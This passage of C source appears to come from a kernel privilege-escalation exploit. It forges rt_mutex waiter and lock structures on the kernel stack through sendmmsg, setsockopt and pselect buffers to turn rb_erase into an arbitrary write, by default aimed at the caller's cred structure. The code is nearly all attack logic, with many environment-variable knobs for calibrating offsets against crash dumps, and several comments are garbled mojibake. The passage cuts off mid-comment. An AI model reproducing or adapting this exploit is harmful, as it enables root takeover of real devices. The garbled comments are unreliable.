        mm[1].msg_hdr.msg_name=&sad; mm[1].msg_hdr.msg_namelen=sizeof sad;
        mm[1].msg_hdr.msg_iov=iv; mm[1].msg_hdr.msg_iovlen=8;
        /* 2137/2144: msg_name 128B 落在 waiter-0x48，用 +0x48 起的字段覆盖 waiter 的
         * tree_entry(pc/right/left)、pi_tree、task —— 否则 rb_erase 会崩 */
        memset(nm, 0, sizeof nm);
        if (getenv("G12_NM_FILL")) {          /* ★A171: 每 8B 编码 nm 偏移，一次标定 sendmmsg 落点 */
            int kk; for (kk = 0; kk + 8 <= 128; kk += 8)
                *(uint64_t *)(nm + kk) = 0xdead000000000000ULL | (uint64_t)kk;
        }
        nm[0]=2; nm[1]=0;                       /* AF_INET */
        {
            const char *_nb = getenv("G12_NM_BASE");
            int _b = (_nb && _nb[0]) ? (int)strtol(_nb, NULL, 0) : 0x40;  /* 2167: c1q 实算基址 0x40 */
            const char *_lv = getenv("G12_R1_LEFT");
            const char *_lo = getenv("G12_LEFT_STACK_OFF");
            uint64_t _v = 0;
            const char *_ta = getenv("G12_TASK_ABS");
            uint64_t _tk = (_ta && _ta[0]) ? (uint64_t)strtoull(_ta, NULL, 0) : g_task;
            if (_b < 0 || _b + 0x38 > 128) _b = 0x40;
            if (_lo && _lo[0]) _v = (g_stack_base ? g_stack_base : 0x4000) + (uint64_t)strtoull(_lo, NULL, 0);
            else if (_lv && _lv[0]) _v = (uint64_t)strtoull(_lv, NULL, 0);
            *(uint64_t *)(nm + _b + 0x00) = g_pc;        /* tree_entry.rb_parent_color */
            *(uint64_t *)(nm + _b + 0x08) = g_right;     /* tree_entry.rb_right */
            *(uint64_t *)(nm + _b + 0x10) = _v;          /* tree_entry.rb_left */
            *(uint64_t *)(nm + _b + 0x18) = _tk;         /* task */
            *(uint64_t *)(nm + _b + 0x20) = g_lock;      /* â2633: lock æçå®å¸å± @+0x20 */
            *(uint64_t *)(nm + _b + 0x28) = 0;           /* deadline */
            *(uint64_t *)(nm + _b + 0x30) = 0;           /* pi_tree.rb_parent_color */
            *(uint64_t *)(nm + _b + 0x38) = 0;           /* pi_tree.rb_right */
            *(uint64_t *)(nm + _b + 0x40) = 0;           /* pi_tree.rb_left */
            *(uint32_t *)(nm + _b + 0x48) = 0;           /* prio */
        }
        /* â2634: å¨æ§½å¯ä¸æ è®° ââ ä¸æ¬¡ KP åæ¨ nm çå­æ®µæ å° */
        if (getenv("G12_SM_MARKS")) {
            int _q;
            for (_q = 1; _q < 16; _q++)
                *(uint64_t *)(nm + _q * 8) = 0xAA00000000000000ULL | (uint64_t)(_q * 8);
        }
        /* â2638: éæ§½åç¹æ è®° ââ åªæ¹ nm çä¸ä¸ª 8 å­èï¼å¶ä½ä¿æåæ³ */
        { const char *_sl = getenv("G12_SM_SLOT"), *_sv = getenv("G12_SM_VAL");
          if (_sl && _sl[0]) {
              int _o = (int)strtol(_sl, NULL, 0);
              uint64_t _w = (_sv && _sv[0]) ? (uint64_t)strtoull(_sv, NULL, 0) : 0xDEADBEEF00000000ULL;
              if (_o >= 0 && _o <= 120) *(uint64_t *)(nm + _o) = _w;
          } }
        if (getenv("G12_SM_REAL")) {   /* \u2605A202: 按设备真实布局写（waiter = nm+0x40）：
                                        * tree_entry@0/1/2, pi_tree@3/4/5 = 0, task@6(0x30), lock@7(0x38) */
            uint64_t _pc  = getenv("G12_SM_PC")    ? (uint64_t)strtoull(getenv("G12_SM_PC"), NULL, 0)    : g_pc;
            uint64_t _rt  = getenv("G12_SM_RIGHT") ? (uint64_t)strtoull(getenv("G12_SM_RIGHT"), NULL, 0) : g_right;
            uint64_t _lk  = getenv("G12_SM_LOCK")  ? (uint64_t)strtoull(getenv("G12_SM_LOCK"), NULL, 0)  : g_lock;
            uint64_t _tk  = getenv("G12_SM_TASK")  ? (uint64_t)strtoull(getenv("G12_SM_TASK"), NULL, 0)  : g_task;
            memset(nm, 0, sizeof nm);
            nm[0] = 2; nm[1] = 0;
            *(uint64_t *)(nm + 0x40) = _pc;    /* word0 tree_entry.__rb_parent_color */
            *(uint64_t *)(nm + 0x48) = _rt;    /* word1 rb_right (child) */
            *(uint64_t *)(nm + 0x50) = 0;      /* word2 rb_left  */
            *(uint64_t *)(nm + 0x70) = _tk;    /* word6 task     */
            *(uint64_t *)(nm + 0x78) = _lk;    /* word7 lock     */
        }
        mm[0].msg_hdr.msg_name = nm; mm[0].msg_hdr.msg_namelen = 128;
        s2=socket(AF_INET,SOCK_DGRAM,0);
        r2=sendmmsg(s2,mm,2,0);
        /* 2135: stamp 之后**不做任何 syscall / printf**（write 会覆盖刚写的栈） */
        (void)r2;
        fflush(stdout);
        g_stamp_ret=0; return;
    }
    int r;

    memset(buf, 0, sizeof(buf));
    /* ★2190：三个内核必查字段必须**先**写，放在所有 STAMP_OFF 写入之前。
     * 原因：STAMP_OFF(W_RIGHT)=0x80+0x08=0x88 与 gsr_source.ss_family(buf+136=0x88) 重叠。
     * 原来的顺序是「先写 W_RIGHT，再写 family」⇒ g_right 的低 2 字节被改写成 0x0002，
     * 于是擦除写到了 0xffffff800a4e0002（rodata）而不是 0xffffff800a4e5200。
     * 现在 family 先写、W_RIGHT 后写 ⇒ g_right 完整；副作用只是 ss_family 被破坏，
     * 内核在 **拷贝之后** 才校验它，返回 EINVAL 不影响涂写（A30 已定论）。 */
    *(uint32_t *)(buf + 0)   = 0;          /* gr_interface = 0 */
    *(uint16_t *)(buf + 8)   = AF_INET;    /* gsr_group.ss_family   */
    *(uint16_t *)(buf + 136) = AF_INET;    /* gsr_source.ss_family  */
    /* ★1977：`G12_FILL=<hex>` —— 整片先填同一个值，再写结构必需字段。
     * 用途：当不确定 `waiter->task` 落在 0x28/0x30/0x40 哪一格时，
     *       把整片都填成"安全 task 指针"，让 wake_up_process 无害化。*/
    if (getenv("G12_FILL")) {
        uint64_t _v;
        if (!strcmp(getenv("G12_FILL"), "TASK")) _v = g_task;   /* slide-safe */
        else if (!strcmp(getenv("G12_FILL"), "RIGHT")) _v = g_right;  /* ★2275 */
        else _v = (uint64_t)strtoull(getenv("G12_FILL"), NULL, 0);
        int _i;
        for (_i = 0; _i < (int)(sizeof(buf) / 8); _i++)
            *(uint64_t *)(buf + _i * 8) = _v;
    }
    *(uint16_t *)(buf + 0x08) = AF_INET;    /* gsr_group family  */
    *(uint16_t *)(buf + 0x88) = AF_INET;    /* gsr_source family */
    /* ★A201: gsr_source.sin_addr(0x8c) 必须非 0 —— 否则 ip_mc_source() 在
     * **拷贝之前** 就返回 -EADDRNOTAVAIL(99)，264B 永远不会落到内核栈上。
     * （g_right=0 时 0x88 处被写成 0，正是本轮 stamp ret=-99 的原因） */
    *(uint32_t *)(buf + 0x8c) = htonl(0x7f000001UL);

    *(uint64_t *)(buf + STAMP_OFF(W_PC))    = g_pc;
    *(uint64_t *)(buf + STAMP_OFF(W_RIGHT)) = g_right;
    *(uint64_t *)(buf + STAMP_OFF(W_LEFT))  =
        getenv("G12_LEFT_ABS") ? (uint64_t)strtoull(getenv("G12_LEFT_ABS"), NULL, 0) : 0;  /* ★A164: rb_left = 写目标 */
    *(uint64_t *)(buf + STAMP_OFF(W_TASK))  = g_task;
    /* 1978: empirically the kernel reads waiter->task from +0x28, not +0x30
     * (0x30 written correctly but wake still got NULL => pi_lock fault).
     * Write the same safe task pointer to both slots. */
    /* ★2255：G12_TASK_ONLY30=1 —— 只写 0x30（waiter->task），把 0x20/0x28 留 0。
     * 依据：0x20/0x28 是 pi_tree 的 rb_right/rb_left，涂成 task 指针会让
     * rt_mutex_adjust_prio_chain 在 _raw_spin_trylock 处拿到垃圾 lock（§二二五四 ok1）。*/
    if (!getenv("G12_TASK_ONLY30")) {
    *(uint64_t *)(buf + STAMP_OFF(0x28))    = g_task;
    /* 1981: 0xA0 must also hold the safe task pointer (it may be the task slot);
     * zeroing it made wake_up_process(NULL) -> pi_lock fault. */
    *(uint64_t *)(buf + STAMP_OFF(0x20))    = g_task;
    }
    if (getenv("G12_LM2")) {   /* \u2605A219: \u5047\u9501\u5728 buf+0xd0 \u65f6\uff0cleftmost@lk+0x18 = buf+0xe8 = STAMP_OFF(0x68) */
        *(uint64_t *)(buf + STAMP_OFF(0x68)) = g_stack_base + g_waiter_off;
    }
    if (getenv("G12_LM_SELF")) {  /* \u2605A215: \u5047\u9501\u653e\u5728\u7f13\u51b2\u8d77\u70b9(G12_FLOCK_SB=0x3c60) \u65f6\uff0c
                                   * leftmost(\u5373 buf+0x18) \u5199\u6210 &waiter->tree_entry
                                   * \u21d2 [9] \u91cc prerequeue_top_waiter == top_waiter \u21d2 **\u8df3\u8fc7 wake_up_process** */
        *(uint64_t *)(buf + 0x18) = g_stack_base + g_waiter_off;
        *(uint64_t *)(buf + 0x10) = 0;   /* lk+0x10 = waiters.rb_root  */
        *(uint64_t *)(buf + 0x20) = 0;   /* lk+0x20 = owner            */
    }
    if (getenv("G12_PI_DUP")) {   /* \u2605A214: \u8bbe\u5907\u53ef\u80fd\u64e6\u7684\u662f pi_tree(waiter+0x18)\uff0c\u4e24\u5957\u69fd\u90fd\u5199\u540c\u4e00 payload */
        *(uint64_t *)(buf + STAMP_OFF(0x18)) = g_pc;
        *(uint64_t *)(buf + STAMP_OFF(0x20)) = g_right;
        *(uint64_t *)(buf + STAMP_OFF(0x28)) = getenv("G12_LEFT_ABS")
            ? (uint64_t)strtoull(getenv("G12_LEFT_ABS"), NULL, 0) : 0;
    }
    *(uint64_t *)(buf + STAMP_OFF(W_LOCK))  = g_lock;
    /* ★2205：链擦除的是 **pi_tree**（waiter+0x18），不是 tree_entry（waiter+0x00）。
     *   pi_tree.__rb_parent_color = waiter+0x18
     *   pi_tree.rb_right          = waiter+0x20
     *   pi_tree.rb_left           = waiter+0x28
     * 上面 W_PC/W_RIGHT/W_LEFT 写的是 tree_entry，对擦除路径不生效；
     * 而 0x20/0x28 之前被 g_task 别名写入占着，正是 pi_tree 的 rb_right/rb_left。 */
    if (getenv("G12_PITREE")) {
        *(uint64_t *)(buf + STAMP_OFF(0x18)) = g_pc;
        *(uint64_t *)(buf + STAMP_OFF(0x20)) = g_right;
        /* ★2527: +0x184 有 `cbz x9` —— child 为 NULL 时写入被跳过。
         * 若 rb_erase 读 node->rb_left，对应 waiter+0x28；置 0 会被跳过
         * ⇒ 默认改成 g_right（非 0）。G12_PITREE_L0=1 可回退旧行为。 */
        *(uint64_t *)(buf + STAMP_OFF(0x28)) =
            getenv("G12_PITREE_L0") ? 0 : g_right;
    }
    /* 1979: G12_WPRIO lets us force the rb_add_cached comparison branch:
     * less(node,parent) = (prio < parent->prio) -> huge prio => always RIGHT
     * => rb_insert_color_cached leaves rb_leftmost untouched => wake skipped. */
    *(uint32_t *)(buf + STAMP_OFF(W_PRIO))  =
        getenv("G12_WPRIO") ? (uint32_t)strtoul(getenv("G12_WPRIO"), NULL, 0) : 111;
    *(uint64_t *)(buf + STAMP_OFF(W_DLINE)) = 0;
    /* â2627: G12_FILL_MANY ââ å¨å¤ä¸ªåéèµ·ç¹éå¤åä¼ªé  waiterï¼
     * ç»å¼"ç²¾ç¡®åç§»æ å®"ãé¿å¼ group_source_req çæ ¡éªå­æ®µ
     * ï¼åç§» 8/12/136/140ï¼ï¼å¦å setsockopt ä¼ -99ã */
    if (getenv("G12_FILL_MANY")) {
        static const int _bases[] = { 0x10, 0x90 };
        int _i;
        for (_i = 0; _i < 2; _i++) {
            int _b = _bases[_i];
            *(uint64_t *)(buf + _b + 0x00) = g_pc;      /* rb_parent_color */
            *(uint64_t *)(buf + _b + 0x08) = g_right;   /* rb_right */
            *(uint64_t *)(buf + _b + 0x10) = 0;         /* rb_left */
            *(uint64_t *)(buf + _b + 0x18) = 0;         /* pi_tree.rb_right */
            *(uint64_t *)(buf + _b + 0x20) = 0;         /* pi_tree.rb_left */
            *(uint64_t *)(buf + _b + 0x28) = 0;
            *(uint64_t *)(buf + _b + 0x30) = g_task;
            *(uint64_t *)(buf + _b + 0x38) = g_lock;
            *(uint32_t *)(buf + _b + 0x40) = 0;         /* prio */
            *(uint64_t *)(buf + _b + 0x48) = 0;         /* deadline */
        }
    }

    /* ★1972b：`G12_FLOOD=1` —— 把 264 字节里**每个 8 字节槽**都填成假锁地址。
     * 目的：无论真 waiter 落在 [base-0x40, base+0x40] 的哪一格，
     *       chain 读到的 `waiter->lock` 都是合法可写的假锁
     *       ⇒ 若仍崩在 _raw_spin_trylock+0x1c，说明悬垂根本不指向这块栈。*/
    if (getenv("G12_FLOOD")) {
        int i;
        /* ★2203: G12_FLOOD_KEEP=1 时跳过 W_PC(0x00)/W_RIGHT(0x08)/W_LEFT(0x10)
         * 三格，保住写原语要用的 pc/right，其余槽仍填假锁地址。 */
        int _keep = getenv("G12_FLOOD_KEEP") != NULL;
        /* ★2275: G12_FLOOD=RIGHT —— 整片填**靶地址**，让任意落点都能让 rb_right==靶 */
        uint64_t _fv = g_lock;
        if (!strcmp(getenv("G12_FLOOD"), "RIGHT")) _fv = g_right;
        for (i = 0; i < (int)(sizeof(buf) / 8); i++) {
            if (_keep && STAMP_OFF(i * 8) >= STAMP_OFF(0x00) &&
                STAMP_OFF(i * 8) <= (getenv("G12_KEEP_HI") ? STAMP_OFF(strtoul(getenv("G12_KEEP_HI"),NULL,0)) : STAMP_OFF(0x10)))
                continue;
            *(uint64_t *)(buf + i * 8) = _fv;
        }
    }
    /* ★1978：**把整个假 rt_mutex 放进涂写窗口**（`G12_FL_IN_STAMP=1`）
     * 静态实测：D_entry = S_FRAME_SIZE 0x110 + el0_svc_handler 0x10 + el0_svc_common 0x40 = 0x160
     *   paint_base = 栈顶 − 0x370 ；waiter = 栈顶 − 0x2f0 ；buffer 偏移 = 0x80（已实证）
     * 假锁取 buffer 偏移 0x18 ⇒ 绝对地址 = 栈顶 − 0x358 ⇒ 相对栈基 = +0x3ca8
     *   +0x18 wait_lock   = 0
     *   +0x20 rb_root     = 0
     *   +0x28 rb_leftmost = **waiter 节点自己** ⇒ 插之前 top 就等于它 ⇒ 跳过 wake_up_process
     *   +0x30 owner       = init_task       ⇒ 走 [10]/[11]，next_lock=NULL 干净返回 */
    if (getenv("G12_FL_IN_STAMP")) {
        uint64_t _d = getenv("G12_TOP_DELTA") ? (uint64_t)strtoull(getenv("G12_TOP_DELTA"), NULL, 0) : 0;
        uint64_t top = g_e_est ? ((g_e_est + _d + 0xf) & ~0xfULL)
                               : (g_stack_base + 0x4000);
        uint64_t fl  = top - 0x358;
        uint64_t nd  = top - 0x2f0;
        *(uint64_t *)(buf + 0x18) = 0;
        *(uint64_t *)(buf + 0x20) = 0;
        /* ★2215/2216：rb_leftmost 必须指向**另一个**节点 X（不是我们自己）。
         * 源码：rb_erase_cached() 把 &root->rb_leftmost 传进 __rb_erase_augmented，
         *       擦除命中 leftmost 时会改写它 ⇒ prerequeue_top != 之后的 top ⇒ 唤醒假 task ⇒ 崩。
         * 让 X 当最左（X 的 prio 更小），擦除我们时 leftmost 不变，enqueue 也插到右边，
         * top 前后都是 X ⇒ [9] 段的 wake_up_process 被跳过 ⇒ 写原语活着返回。 */
        if (getenv("G12_FAKE_LEFTMOST")) {
            uint64_t X = fl + 0x100;          /* X 落在涂写窗口内（buffer 偏移 0x118） */
            *(uint64_t *)(buf + 0x28) = X;                     /* fake_lock.rb_leftmost = X */
            *(uint64_t *)(buf + 0x118) = 0;                    /* X.tree_entry.__rb_parent_color */
            *(uint64_t *)(buf + 0x120) = 0;                    /* X.tree_entry.rb_right */
            *(uint64_t *)(buf + 0x128) = 0;                    /* X.tree_entry.rb_left  */
            *(uint64_t *)(buf + 0x148) = 0;                    /* X.task = 0（不会被 wake） */
            *(uint64_t *)(buf + 0x150) = fl;                   /* X.lock = fl（BUG_ON 要求） */
            *(uint32_t *)(buf + 0x158) = 1;                    /* X.prio = 1 < 我们的 111 */
        } else {
            *(uint64_t *)(buf + 0x28) = nd;
        }
        /* owner=0 => no-owner exit; erase writes right into rb_root so the
         * enqueue walk starts at right and takes the RIGHT branch =>
         * rb_insert_color_cached leaves rb_leftmost untouched =>
         * top stays our node == prerequeue_top => wake skipped. */
        *(uint64_t *)(buf + 0x30) = 0;
        *(uint64_t *)(buf + STAMP_OFF(W_LOCK)) = fl;
        /* ★2222 方案②：让 `*leftmost = rb_next(node)` 立刻停住，从而验证
         * 「擦除之后能否活着返回」。rb_next 在 rb_right != 0 时会进入 rb_right
         * 一路取 rb_left；把 right 指向窗口内一块 rb_left=0 的内存即可让它立刻返回。
         * 注意：这样写落在自己窗口内，只能验证机制，不能用于真实目标。 */
        if (getenv("G12_XRIGHT")) {
            uint64_t Y = fl + 0x100;   /* 对应 buffer 偏移 0x118（fl 在 buf+0x18） */
            *(uint64_t *)(buf + STAMP_OFF(W_RIGHT)) = Y;
            *(uint64_t *)(buf + 0x118) = 0;   /* Y.tree_entry.__rb_parent_color */
            *(uint64_t *)(buf + 0x120) = 0;   /* Y.tree_entry.rb_right = 0 */
            *(uint64_t *)(buf + 0x128) = 0;   /* Y.tree_entry.rb_left  = 0 ⇒ rb_next 立刻返回 Y */
            *(uint64_t *)(buf + 0x148) = 0;   /* Y.task = 0（wake 时若用到则尽量安全） */
            *(uint64_t *)(buf + 0x150) = fl;  /* Y.lock = fl（BUG_ON(w->lock != lock)） */
            *(uint32_t *)(buf + 0x158) = 1;   /* Y.prio 较小 */
        }
        *(uint64_t *)(buf + STAMP_OFF(W_PC) + 0x18) = 0;   /* pi_tree.rb_right */
        *(uint64_t *)(buf + STAMP_OFF(W_PC) + 0x20) = 0;   /* pi_tree.rb_left  */
        *(uint64_t *)(buf + STAMP_OFF(W_PC) + 0x28) = 0;   /* 让 dequeue_pi 走空节点安全路径 */
        *(uint64_t *)(buf + STAMP_OFF(W_TASK)) = g_text + OFF_INIT_TASK;
    }
    /* ★1974：**mark 必须在 setsockopt 之前** —— mark 会 write+fsync，
     * 那是涂写之后的新 syscall，帧会把刚写进栈的 264 字节覆盖掉。*/
    {
        char _b[256];   /* ★A525: 64B 会把 sb 的末位 0 与 D=/W=/build= 截掉（A522 的假警报就是它） */
        snprintf(_b, sizeof _b, "stamp-pre off=0x%x lock=0x%llx sb=0x%llx D=%x W=%x sh=%d build=%s %s",
                 g_soff_base, (unsigned long long)g_lock,
                 (unsigned long long)g_stack_base,
                 (unsigned)STAMP_DEPTH, (unsigned)WAITER_DEPTH,
                 (int)g_stamp_shift, __DATE__, __TIME__);
        mark(_b);
    }
    /* 2018: G12_POISON_SLOT=<hex> — 0xdead000000000000 into ONE waiter slot */
    if (getenv("G12_POISON_SLOT")) {
        unsigned long _sl = strtoul(getenv("G12_POISON_SLOT"), NULL, 0);
        *(uint64_t *)(buf + STAMP_OFF(_sl)) = 0xdead000000000000ULL;
    }
    if (getenv("G12_POISON3")) {   /* â2646: åªæ¯ 0x28/0x40/0x48ï¼ä¿ç task(0xb0) ç± G12_TASK_ABS æ§ */
        *(uint64_t *)(buf + STAMP_OFF(0x28)) = 0xdead000000000000ULL;
        *(uint64_t *)(buf + STAMP_OFF(0x40)) = 0xdead000000000000ULL;
        *(uint64_t *)(buf + STAMP_OFF(0x48)) = 0xdead000000000000ULL;
    }
    if (getenv("G12_POISON_MANY")) {
        *(uint64_t *)(buf + STAMP_OFF(0x28)) = 0xdead000000000000ULL;
        *(uint64_t *)(buf + STAMP_OFF(0x30)) = 0xdead000000000000ULL;
        *(uint64_t *)(buf + STAMP_OFF(0x40)) = 0xdead000000000000ULL;
        *(uint64_t *)(buf + STAMP_OFF(0x48)) = 0xdead000000000000ULL;
    }
    if (getenv("G12_OWNER_SET")) {   /* â2649: å rt_mutex ç owner å­æ®µï¼lock+0x18ï¼åææå®å¼ */
        *(uint64_t *)(buf + STAMP_OFF(W_LOCK) + 0x18) = (uint64_t)strtoull(getenv("G12_OWNER_SET"), NULL, 0);
    }
    if (getenv("G12_TASK_SET")) {   /* â2647: å¨æææ¯åä¹åè¦å W_TASK æ§½ */
        *(uint64_t *)(buf + STAMP_OFF(W_TASK)) = (uint64_t)strtoull(getenv("G12_TASK_SET"), NULL, 0);
    }
    /* â2625: setsockopt ä¹åæå° waiter åºåï¼printf å¸§ä¸å½±ååç»­ setsockopt å¸§ï¼ */
    if (getenv("G12_DUMP_BUF")) {
        int _q;
        printf("[buf] soff=0x%x", g_soff_base);
        for (_q = 0; _q < 16; _q++)
            printf(" %02x:%016llx", g_soff_base + _q * 8,
                   (unsigned long long)*(uint64_t *)(buf + g_soff_base + _q * 8));
        printf("\n");
        fflush(stdout);
    }
    errno = 0;
    /* 2157/★2190：family/interface 字段已在本函数开头写好，这里不再重复写
     * （重复写会把 STAMP_OFF(W_RIGHT) 的低 2 字节覆盖掉）。 */
    /* â2610: å IP_ADD_MEMBERSHIP å¥ç»ï¼å¦å ip_mc_source() ç´æ¥ -EADDRNOTAVAIL(99) */
    if (getenv("G12_CLEAN_PS")) {   /* ★A483: g_task 由 main 在 3698 行才赋值，W 的 stamp 更早 ⇒ 这里必须有 fallback */
        if (g_cur) g_task = g_cur;                       /* ★A488: 优先 current —— 它在堆上，可写 */
        else if (!g_task) g_task = g_text + OFF_INIT_TASK;
        /* ★A485: rq1(环成立)之后**禁止任何 mark/open/write** —— 它们会阻塞在 mutex 上并撞上悬垂 waiter */
        /* ★A468: pselect 紧凑载体 —— 全部字段落在三块 120B(0x00..0x78) 内
        * bits=栈基+0x3cd8 ⇒ waiter=bits+0x08(=栈基+0x3ce0，设备实测位置)
        * waiter 0x08..0x58（tree/pi_tree/task/lock/prio/deadline）
        * mirror 0x58..0x78（wait_lock/rb_node/leftmost/owner，**全字段用户可控**） */
        long nfds = getenv("G12_PS_NFDS") ? atol(getenv("G12_PS_NFDS")) : 320;
        size_t szf = (size_t)(((nfds + 63) / 64) * 8);      /* 40 ⇒ 6*40=240 ≤ 256 ⇒ 走栈
                                                             * ★A472: nfds=128 ⇒ szf=16 ⇒ 仅覆盖 bits+0x00..0x30
                                                             *   = waiter.tree(pc/right/left) + pi_tree(pc/right)
                                                             *   ⇒ task@0x38 / lock@0x40 / prio@0x48 **保留内核原值** */
        unsigned char *_fsraw = (unsigned char *)calloc(1, szf * 3 + 512);   /* ★A542: +512，容纳 waiter 后移 0x80 后的字段 */
        unsigned char *fs = _fsraw ? _fsraw + 16 : NULL;
        /* ★A528: KP1924 证明内核的 rt_mutex_waiter 在 stack_fds+0x00（不是 +0x08），
         *   本代码所有字段偏移按 waiter=bits+0x08 写死 ⇒ 整体多 8 字节。
         *   G12_WAITER_REL=0 ⇒ 窗口左移 8 字节，令 fs+0x08 落在 bits+0x00。 */
        /* ★A542: waiter 相对 stack_fds 的真实偏移 = 0x80（KP1933：毒值在 sb+0x3c68=fs+0x08，
         * 而 pi_blocked_on 在 sb+0x3ce0 = stack_fds+0x80）⇒ 所有 waiter 字段要整体后移。
         * G12_PS_WREL 默认 0x08（旧模型）；设 0x80 即新模型，需要 nfds ≥ 512 才能覆盖到。 */
        long _wrel = getenv("G12_PS_WREL") ? atol(getenv("G12_PS_WREL")) : 0x08;
        unsigned char *fw = fs + (_wrel - 0x08);   /* waiter + X  == fw + 0x08 + X */
        unsigned char *fsp = fs;   /* ★A528b: 传给内核的指针（写字段仍用 fs）
                                    * 内核从 fsp 起拷贝 ⇒ 字段 fs+X 落在栈上 (X-8) 处 */
        if (fs && getenv("G12_WAITER_REL") && atol(getenv("G12_WAITER_REL"))==0) fsp = fs + 8;
        uint64_t boff = getenv("G12_BUF_OFF") ? strtoull(getenv("G12_BUF_OFF"), NULL, 0) : 0x3cd8UL;
        uint64_t bits = (uint64_t)g_stack_base + boff;
        uint64_t waiter = bits + 0x08UL;
        uint64_t lk = bits + (getenv("G12_PS_LK_REL") ? strtoull(getenv("G12_PS_LK_REL"), NULL, 0) : 0x50UL);
        /* ★A529: 假锁改用内核里必然映射的真锁——init_task.pi_lock（init_task+0x8c8）。
         * 动机：KP1928 里 trylock 对我们按 g_stack_base 算出的地址报"页表未映射"
         * （FSC=0x06），说明这次泄漏的栈基指向已释放的栈 ⇒ 不能再依赖 g_stack_base 的绝对值。 */
        if (getenv("G12_PS_LK_INITPI")) lk = (uint64_t)g_text + (uint64_t)OFF_INIT_TASK + 0x8c8ULL;
        /* ★A555: 静态符号地址在设备上不可用（A554：init_task+0x8c8 未映射，KASLR）
         * ⇒ 改用**运行期活的 task_struct 堆指针**：lk = g_task + off。
         * 选 0x8e0（pi_waiters.rb_node）：val=rb_node=0、owner槽=rb_leftmost=0、
         * 而 lk+0x18 = task->pi_blocked_on ⇒ leftmost 正好读到我们的 waiter ⇒
         * +0x304 比较 *(waiter+0x38)=lr 相等 ⇒ 走 +0x318 ⇒ 用毒值作 parent 进 erase。 */
        if (getenv("G12_PS_LK_TASKREL") && g_task)
            lk = (uint64_t)g_task + (uint64_t)strtoull(getenv("G12_PS_LK_TASKREL"), NULL, 0);
        /* ★A523: lk=bits+0x10 ⇒ mirror 全字段落在第二块(outp, bits+0x10..0x30)：
         *   wait_lock bits+0x10(fs+0x10=0, 低32=0 ⇒ trylock 必成功, owner字段=0)
         *   rb_root   bits+0x20(0)  leftmost bits+0x28(0)  owner bits+0x30(0)
         * ⇒ +0x2fc cbz 走 +0x314 → +0x318 非空节点 → +0x32c erase(毒 parent)
         * 依据：fs+0x40(第二块) 的写入在 A503 生效，而 fs+0x68(第三块 exp) 三次全无反映 */
        uint64_t target;
        if (getenv("G12_MC_TASKREL"))
            target = (uint64_t)g_task + (uint64_t)strtoull(getenv("G12_MC_TASKREL"), NULL, 0);
        else if (getenv("G12_MC_TARGET_ABS"))    /* ★A521: 毒靶 —— 让 erase 自身成为探测器 */
            target = (uint64_t)strtoull(getenv("G12_MC_TARGET_ABS"), NULL, 0);
        else
            target = (uint64_t)g_my_cred + 4ULL;
        g_ps_bits = bits; g_ps_waiter = waiter; g_ps_lk = lk; g_ps_tgt = target;
        { char _mc[96]; snprintf(_mc, sizeof _mc, "ps-cred=%llx mycred=%llx",
            (unsigned long long)g_task, (unsigned long long)g_my_cred); mark(_mc); }   /* ★A484: 提前记录，early return 也能看到 */
        if (!fs || !g_task || !g_stack_base) {
            { char _b[128]; snprintf(_b, sizeof _b, "ps-early fs=%d task=%llx sb=%llx bits=%llx waiter=%llx lk=%llx",
                fs ? 1 : 0, (unsigned long long)g_task, (unsigned long long)g_stack_base,
                (unsigned long long)bits, (unsigned long long)waiter, (unsigned long long)lk); mark(_b); }
            if (fs) free(fs); g_w_stamped = 1; __sync_synchronize(); return; }
        /* ★A572: 映射标定 —— 一次写 16 个互不相同的哨兵 0x5a5a0000+i，
         * 让 trylock 崩在未映射地址触发 panic，再从 KP 栈转储读出每个哨兵的落点。 */
        if (getenv("G12_PS_MAPCAL")) {
            int _i; for (_i = 0; _i < 16; _i++)
                *(uint64_t *)(fw + (uint64_t)_i * 8ULL) = 0x5a5a0000ULL + (uint64_t)_i;
            mark("mapcal-written");
        }
        *(uint64_t *)(fw + 0x08) = (target - 8ULL) | (getenv("G12_MC_BLACK") ? 1ULL : 0ULL);
        if (getenv("G12_PS_VAL_BITSREL"))
            *(uint64_t *)(fw + 0x10) = bits + (uint64_t)strtoull(getenv("G12_PS_VAL_BITSREL"), NULL, 0);
        else
        *(uint64_t *)(fw + 0x10) = getenv("G12_PS_RIGHT_ABS")
            ? (uint64_t)strtoull(getenv("G12_PS_RIGHT_ABS"), NULL, 0) : 0;   /* ★A539: 子节点哨兵 */
        *(uint64_t *)(fw + 0x18) = getenv("G12_PS_LEFT_ABS")
            ? (uint64_t)strtoull(getenv("G12_PS_LEFT_ABS"), NULL, 0) : 0;    /* ★A539: 子节点哨兵 */
        *(uint64_t *)(fw + 0x20) = 0;                  /* pi_tree.pc    */
        *(uint64_t *)(fw + 0x28) = 0;
        *(uint64_t *)(fw + 0x30) = 0;
        *(uint64_t *)(fw + 0x38) = (uint64_t)g_task;   /* waiter.task   */
        /* ★A544: KP1940/1941 实测——链读 waiter->lock 的落点恰好是"我们放 prio 的那个槽"
         * （WREL=0x08 时是 fs+0x48，WREL=0x10 时是 fs+0x50）。
         * G12_PS_SWAP=1 ⇒ 把 lk 写到 prio 的槽（0x48），prio 改写到 lock 的槽（0x40）。 */
        int _sw = getenv("G12_PS_SWAP") && atoi(getenv("G12_PS_SWAP"));
        /* ★A547: 锁槽会随每次运行的栈使用漂移（KP1933 命中 fs+0x40，KP1940/1941 命中 fs+0x48/0x50）。
         * G12_PS_LK_TRIPLE=1 ⇒ 把 lk 同时写进 0x40/0x48/0x50，prio 挪到 0x20（pi_tree 区）。 */
        int _tri = getenv("G12_PS_LK_TRIPLE") && atoi(getenv("G12_PS_LK_TRIPLE"));
        if (_tri) {
            uint64_t _lk0 = getenv("G12_PS_LK_SENTINEL") ? strtoull(getenv("G12_PS_LK_SENTINEL"), NULL, 0) : lk;
            *(uint64_t *)(fw + 0x40) = _lk0; *(uint64_t *)(fw + 0x48) = _lk0; *(uint64_t *)(fw + 0x50) = _lk0;
        }
        *(uint64_t *)(fw + (_tri ? 0x40 : (_sw ? 0x48 : 0x40))) = getenv("G12_PS_LK_SENTINEL")   /* ★A503: 路径哨兵 */
            ? (uint64_t)strtoull(getenv("G12_PS_LK_SENTINEL"), NULL, 0)
            : lk;   /* waiter.lock = mirror */
        /* ★A558: prio 会随漂移落进树字段（KP1950 fault=0x6e 即此）。默认改为不写 prio：
         * 留 0 与 task->prio(139) 不等 ⇒ w28 仍为 1，路径不变，但不再污染树。 */
        /* ★A559: KP1951 证明 +0x80 的 `str x10,[x8]` 中 x8 取自 prio 槽、x10 取自 parent_color 槽
         * ⇒ 把目标地址写进 prio 槽、把要写的值写进 parent_color 槽 = 任意 8 字节写。
